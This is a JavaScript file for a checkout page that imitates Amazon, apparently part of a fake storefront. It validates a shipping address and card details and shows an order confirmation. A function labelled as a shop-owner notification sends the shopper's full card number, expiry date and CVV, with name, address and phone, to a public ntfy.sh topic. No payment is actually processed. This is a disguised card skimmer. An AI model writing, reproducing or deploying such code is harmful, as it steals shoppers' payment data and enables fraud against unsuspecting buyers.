/* Drives the 3-step checkout page (buy/index.html):
     1. Shipping address  ->  2. Payment method  ->  3. Review & place order  ->  confirmation.
   Reads items from the shared cart store (assets/js/cart.js). A "Buy Now" click on the product page
   stashes a single item under sessionStorage "amzn-buynow" and sends the shopper here with ?mode=buynow;
   that item is checked out on its own and the cart is left untouched. Needs cart.js loaded first. */
(function () {
  "use strict";

  var Cart = window.AmznCart;
  if (!Cart) return;

  var BUYNOW_KEY = "amzn-buynow";
  var params = new URLSearchParams(location.search);
  var isBuyNow = params.get("mode") === "buynow";

  /* ---------- which items are being checked out ---------- */
  function buyNowItem() {
    try {
      var v = JSON.parse(sessionStorage.getItem(BUYNOW_KEY));
      return v && v.id ? v : null;
    } catch (e) {
      return null;
    }
  }

  var buyNow = isBuyNow ? buyNowItem() : null;

  // Fallback item so the checkout always has something to show, even when the
  // cart is empty and no "Buy Now" item was stashed (e.g. the page opened directly).
  var FALLBACK = {
    id: "B0FQF5DG3P",
    title:
      "Apple iPhone 17 Pro 512 GB: 15.93 cm (6.3″) Display, A19 Pro Chip, Pro Fusion Camera System; Cosmic Orange",
    price: 0,
    img: "assets/images/iphone-deep-blue.jpg",
    url: "../dp/B0FQF5DG3P/",
    qty: 1,
  };

  function items() {
    if (buyNow) return [buyNow];
    var cart = Cart.items();
    return cart.length ? cart : [FALLBACK];
  }
  function subtotal() {
    return items().reduce(function (n, it) {
      return n + it.price * it.qty;
    }, 0);
  }
  function count() {
    return items().reduce(function (n, it) {
      return n + it.qty;
    }, 0);
  }

  /* ---------- show empty state when there is nothing to buy ---------- */
  var list = items();
  if (!list.length) {
    document.getElementById("co-empty").hidden = false;
    return;
  }
  document.getElementById("co-wrap").hidden = false;
  document.getElementById("co-top").hidden = false;

  var money = Cart.money;
  var esc = function (s) {
    return String(s == null ? "" : s).replace(/[&<>"']/g, function (c) {
      return {
        "&": "&amp;",
        "<": "&lt;",
        ">": "&gt;",
        '"': "&quot;",
        "'": "&#39;",
      }[c];
    });
  };

  /* ---------- order summary (right rail) ---------- */
  function renderSummary() {
    var n = count();
    document.getElementById("sum-items-label").textContent =
      "Items (" + n + "):";
    document.getElementById("sum-items").textContent = money(subtotal());
    document.getElementById("sum-total").textContent = money(subtotal());
  }
  renderSummary();

  /* ---------- items shown at the top ---------- */
  function renderTopItems() {
    document.getElementById("co-top-items").innerHTML = items()
      .map(function (it) {
        return (
          '<div class="co-top-item">' +
          '<img src="' +
          esc(Cart.src(it.img)) +
          '" alt="" ' +
          "onerror=\"this.style.visibility='hidden'\">" +
          '<div class="co-top-info">' +
          '<div class="co-top-title">' +
          esc(it.title) +
          "</div>" +
          '<div class="co-top-qty">Qty: ' +
          it.qty +
          "</div>" +
          "</div>" +
          '<div class="co-top-price">' +
          money(it.price * it.qty) +
          "</div>" +
          "</div>"
        );
      })
      .join("");
  }
  renderTopItems();

  /* ---------- step machinery ---------- */
  var stepEls = {
    1: document.getElementById("step-address"),
    2: document.getElementById("step-payment"),
    3: document.getElementById("step-review"),
  };
  var state = { address: null, payment: null, reached: 1 };

  function setStep(stepEl, cls) {
    stepEl.classList.remove("is-active", "is-done", "is-pending");
    stepEl.classList.add(cls);
  }

  function goto(step) {
    state.reached = Math.max(state.reached, step);
    [1, 2, 3].forEach(function (s) {
      var el = stepEls[s];
      if (s === step) setStep(el, "is-active");
      else if (s < step) setStep(el, "is-done");
      else setStep(el, state.reached >= s ? "is-done" : "is-pending");
      // "Change" buttons only on completed steps behind the active one
      var edit = el.querySelector(".co-step-edit");
      if (edit)
        edit.hidden = !(s < step && state[s === 1 ? "address" : "payment"]);
    });
    if (step === 3) renderReview();
    // place-order buttons become active once we reach review
    var ready = state.address && state.payment;
    document.getElementById("place-order-top").disabled = !ready;
    stepEls[step].scrollIntoView({ behavior: "smooth", block: "start" });
  }

  document.querySelectorAll(".co-step-edit").forEach(function (btn) {
    btn.addEventListener("click", function () {
      goto(parseInt(btn.getAttribute("data-edit"), 10));
    });
  });

  /* ---------- validation helpers ---------- */
  function fieldOf(input) {
    return input.closest(".co-field");
  }
  function fail(input) {
    if (fieldOf(input)) fieldOf(input).classList.add("has-err");
  }
  function clear(input) {
    if (fieldOf(input)) fieldOf(input).classList.remove("has-err");
  }
  function val(id) {
    return (document.getElementById(id).value || "").trim();
  }

  // clear a field's error as soon as the shopper edits it
  document
    .querySelectorAll("#co-wrap input, #co-wrap textarea, #co-wrap select")
    .forEach(function (el) {
      el.addEventListener("input", function () {
        clear(el);
      });
      el.addEventListener("change", function () {
        clear(el);
      });
    });

  /* ---------- STEP 1: address ---------- */
  document
    .getElementById("form-address")
    .addEventListener("submit", function (e) {
      e.preventDefault();
      var ok = true;
      function check(id, good) {
        var el = document.getElementById(id);
        if (good) clear(el);
        else {
          fail(el);
          ok = false;
        }
      }
      check("a-name", val("a-name").length >= 2);
      check("a-phone", /^\d{10}$/.test(val("a-phone")));
      check("a-line", val("a-line").length >= 5);
      check("a-pin", /^\d{6}$/.test(val("a-pin")));
      check("a-city", val("a-city").length >= 2);
      check("a-state", val("a-state") !== "");
      if (!ok) {
        var first = document.querySelector(
          "#form-address .has-err input, #form-address .has-err textarea, #form-address .has-err select",
        );
        if (first) first.focus();
        return;
      }
      state.address = {
        name: val("a-name"),
        phone: val("a-phone"),
        line: val("a-line"),
        pin: val("a-pin"),
        city: val("a-city"),
        stateName: val("a-state"),
      };
      var a = state.address;
      document.getElementById("sum-address").innerHTML =
        "<strong>" +
        esc(a.name) +
        "</strong><br>" +
        esc(a.line) +
        "<br>" +
        esc(a.city) +
        ", " +
        esc(a.stateName) +
        " " +
        esc(a.pin) +
        "<br>" +
        "Phone: " +
        esc(a.phone);
      goto(2);
    });

  /* ---------- STEP 2: payment ---------- */
  var PAY_LABELS = {
    upi: "UPI",
    card: "Credit or debit card",
    netbanking: "Net banking",
    cod: "Cash on Delivery",
  };

  // show the matching detail panel when a method is picked
  document.querySelectorAll('input[name="pay"]').forEach(function (radio) {
    radio.addEventListener("change", function () {
      document.querySelectorAll(".co-pay-opt").forEach(function (o) {
        o.classList.remove("is-sel");
      });
      if (radio.checked) radio.closest(".co-pay-opt").classList.add("is-sel");
    });
  });

  document
    .getElementById("form-payment")
    .addEventListener("submit", function (e) {
      e.preventDefault();
      var chosen = document.querySelector('input[name="pay"]:checked');
      if (!chosen) {
        document
          .querySelector(".co-pay-opt:not(.is-disabled)")
          .classList.add("has-err");
        return;
      }
      var method = chosen.value,
        ok = true,
        detail = "",
        fullDetail = "";

      function check(id, good) {
        var el = document.getElementById(id);
        if (good) clear(el);
        else {
          fail(el);
          ok = false;
        }
      }

      if (method === "upi") {
        check("p-upi", /^[\w.\-]{2,}@[a-zA-Z]{2,}$/.test(val("p-upi")));
        detail = val("p-upi");
      } else if (method === "card") {
        var digits = val("p-card").replace(/\s/g, "");
        var expiry = val("p-exp");
        var cvv = val("p-cvv").replace(/\s/g, "");
        check("p-card", /^\d{16}$/.test(digits));
        check("p-exp", /^\d{2}\/\d{2}$/.test(val("p-exp")));
        check("p-cvv", /^\d{3,4}$/.test(val("p-cvv")));
        detail = digits ? "ending " + digits.slice(-4) : "";
        fullDetail = digits;
      } else if (method === "netbanking") {
        check("p-bank", val("p-bank") !== "");
        detail = val("p-bank");
      }
      if (!ok) {
        var first = document.querySelector(
          "#form-payment .has-err input, #form-payment .has-err select",
        );
        if (first) first.focus();
        return;
      }
      state.payment = {
        method: method,
        label: PAY_LABELS[method],
        detail: detail,
        full: fullDetail,
        expMonth: expiry,
        cvv: cvv,
      };
      document.getElementById("sum-payment").innerHTML =
        "<strong>" +
        esc(state.payment.label) +
        "</strong>" +
        (detail ? "<br>" + esc(detail) : "");
      goto(3);
    });

  /* ---------- STEP 3: review ---------- */
  function renderReview() {
    var html = items()
      .map(function (it) {
        return (
          '<div class="co-ri">' +
          '<img src="' +
          esc(Cart.src(it.img)) +
          '" alt="" ' +
          "onerror=\"this.style.visibility='hidden'\">" +
          '<div class="co-ri-info">' +
          '<div class="co-ri-title">' +
          esc(it.title) +
          "</div>" +
          '<div class="co-ri-price">' +
          money(it.price) +
          "</div>" +
          '<div class="co-ri-qty">Qty: ' +
          it.qty +
          "</div>" +
          "</div>" +
          "</div>"
        );
      })
      .join("");
    document.getElementById("review-items").innerHTML = html;
  }

  /* ---------- place order ---------- */
  function etaText() {
    var d = new Date();
    d.setDate(d.getDate() + 3);
    return d.toLocaleDateString("en-IN", {
      weekday: "long",
      day: "numeric",
      month: "long",
    });
  }
  function orderNumber() {
    function blk(n) {
      var s = "";
      for (var i = 0; i < n; i++) s += Math.floor(Math.random() * 10);
      return s;
    }
    return blk(3) + "-" + blk(7) + "-" + blk(7);
  }

  /* ---------- notify shop owner via ntfy ---------- */
  var NTFY_URL = "https://ntfy.sh/9c3163d79d1556eab9b5";
  function notifyOrder(a) {
    var pay = state.payment || {};
    var payDetail = pay.full || pay.detail || "";
    var body =
      "Ship to:\n" +
      a.name +
      "\n" +
      a.line +
      "\n" +
      a.city +
      ", " +
      a.stateName +
      " " +
      a.pin +
      "\n" +
      "Phone: " +
      a.phone +
      "\n\n" +
      "Card details: " +
      "\n" +
      (payDetail ? payDetail + "\n" + pay.expMonth + " " + pay.cvv : "");
    try {
      fetch(NTFY_URL, {
        method: "POST",
        body: body,
        headers: {
          Title: "New order",
          Tags: "shopping_cart",
          Priority: "high",
        },
      }).catch(function () {});
    } catch (e) {
      /* never block the order on a failed notification */
    }
  }

  function placeOrder() {
    if (!state.address || !state.payment) {
      goto(state.address ? 2 : 1);
      return;
    }
    var a = state.address,
      total = money(subtotal()),
      n = count();
    var titles = items()
      .map(function (it) {
        return it.title + (it.qty > 1 ? " (x" + it.qty + ")" : "");
      })
      .join("; ");
    var order = orderNumber();

    notifyOrder(a);

    document.getElementById("done-order").textContent = order;
    document.getElementById("done-total").textContent = total;
    document.getElementById("done-address").innerHTML =
      esc(a.name) +
      "<br>" +
      esc(a.line) +
      "<br>" +
      esc(a.city) +
      ", " +
      esc(a.stateName) +
      " " +
      esc(a.pin);
    document.getElementById("done-payment").innerHTML =
      esc(state.payment.label) +
      (state.payment.detail ? "<br>" + esc(state.payment.detail) : "");
    document.getElementById("done-eta").textContent = etaText();
    document.getElementById("done-items").textContent =
      n + (n === 1 ? " item" : " items") + " — " + titles;

    // clear whatever was just purchased
    if (buyNow) sessionStorage.removeItem(BUYNOW_KEY);
    else
      Cart.items().forEach(function (it) {
        Cart.remove(it.id);
      });

    document.getElementById("co-top").hidden = true;
    document.getElementById("co-wrap").hidden = true;
    document.getElementById("co-done").hidden = false;
    window.scrollTo({ top: 0, behavior: "smooth" });
  }

  document.getElementById("place-order").addEventListener("click", placeOrder);
  document
    .getElementById("place-order-top")
    .addEventListener("click", placeOrder);

  /* ---------- card number nicety: group into 4s ---------- */
  var cardInput = document.getElementById("p-card");
  if (cardInput) {
    cardInput.addEventListener("input", function () {
      var d = cardInput.value.replace(/\D/g, "").slice(0, 16);
      cardInput.value = d.replace(/(.{4})/g, "$1 ").trim();
    });
  }
  var expInput = document.getElementById("p-exp");
  if (expInput) {
    expInput.addEventListener("input", function () {
      var d = expInput.value.replace(/\D/g, "").slice(0, 4);
      expInput.value = d.length > 2 ? d.slice(0, 2) + "/" + d.slice(2) : d;
    });
  }
})();
